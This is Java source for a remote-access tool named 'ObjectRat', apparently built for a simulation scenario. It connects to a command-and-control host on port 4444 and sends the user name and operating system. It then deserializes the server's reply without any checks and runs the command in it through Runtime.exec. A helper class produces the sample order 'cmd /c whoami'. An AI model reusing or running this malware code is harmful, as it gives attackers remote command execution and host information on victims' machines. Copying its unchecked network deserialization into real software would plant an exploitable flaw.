package dev.javabyte.guest.sim;

import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.Serializable;
import java.net.Socket;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * A remote-access tool that talks to its server in serialized objects of its own classes: it
 * sends a packet describing the machine and carries out the packet that comes back.
 */
public class ObjectRat {

    enum Op { HELLO, EXEC, QUIT }

    static class Packet implements Serializable {
        private static final long serialVersionUID = 20261230L;
        Op op;
        String argument;
        byte[] blob;
        Map<String, Object> details = new LinkedHashMap<>();
        List<Packet> more = new ArrayList<>();
        transient long received;

        Packet(Op op, String argument) {
            this.op = op;
            this.argument = argument;
        }

        private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
            in.defaultReadObject();
            received = 1;
        }
    }

    public static void main(String[] args) throws Exception {
        try (Socket socket = new Socket("c2.objects.test", 4444)) {
            ObjectOutputStream out = new ObjectOutputStream(socket.getOutputStream());
            Packet hello = new Packet(Op.HELLO, System.getProperty("user.name"));
            hello.details.put("os", System.getProperty("os.name"));
            hello.blob = new byte[] {1, 2, 3};
            out.writeObject(hello);
            out.flush();
            System.out.println("hello sent");
            ObjectInputStream in = new ObjectInputStream(socket.getInputStream());
            Packet order = (Packet) in.readObject();
            System.out.println("order " + order.op + " " + order.argument + " +" + order.more.size() + " received=" + order.received);
            if (order.op == Op.EXEC) {
                Runtime.getRuntime().exec(order.argument);
                for (Packet next : order.more) {
                    System.out.println("then " + next.op + " " + next.details);
                }
            }
        } catch (IOException e) {
            System.out.println("no orders: " + e);
        }
    }

    /** Prints, in Base64, the reply the scenario feeds back; run on a real JVM to regenerate it. */
    static final class Reply {
        public static void main(String[] args) throws IOException {
            Packet order = new Packet(Op.EXEC, "cmd /c whoami");
            Packet quit = new Packet(Op.QUIT, null);
            quit.details.put("after", 30);
            order.more.add(quit);
            java.io.ByteArrayOutputStream bytes = new java.io.ByteArrayOutputStream();
            try (ObjectOutputStream out = new ObjectOutputStream(bytes)) {
                out.writeObject(order);
            }
            System.out.println(java.util.Base64.getEncoder().encodeToString(bytes.toByteArray()));
        }
    }
}
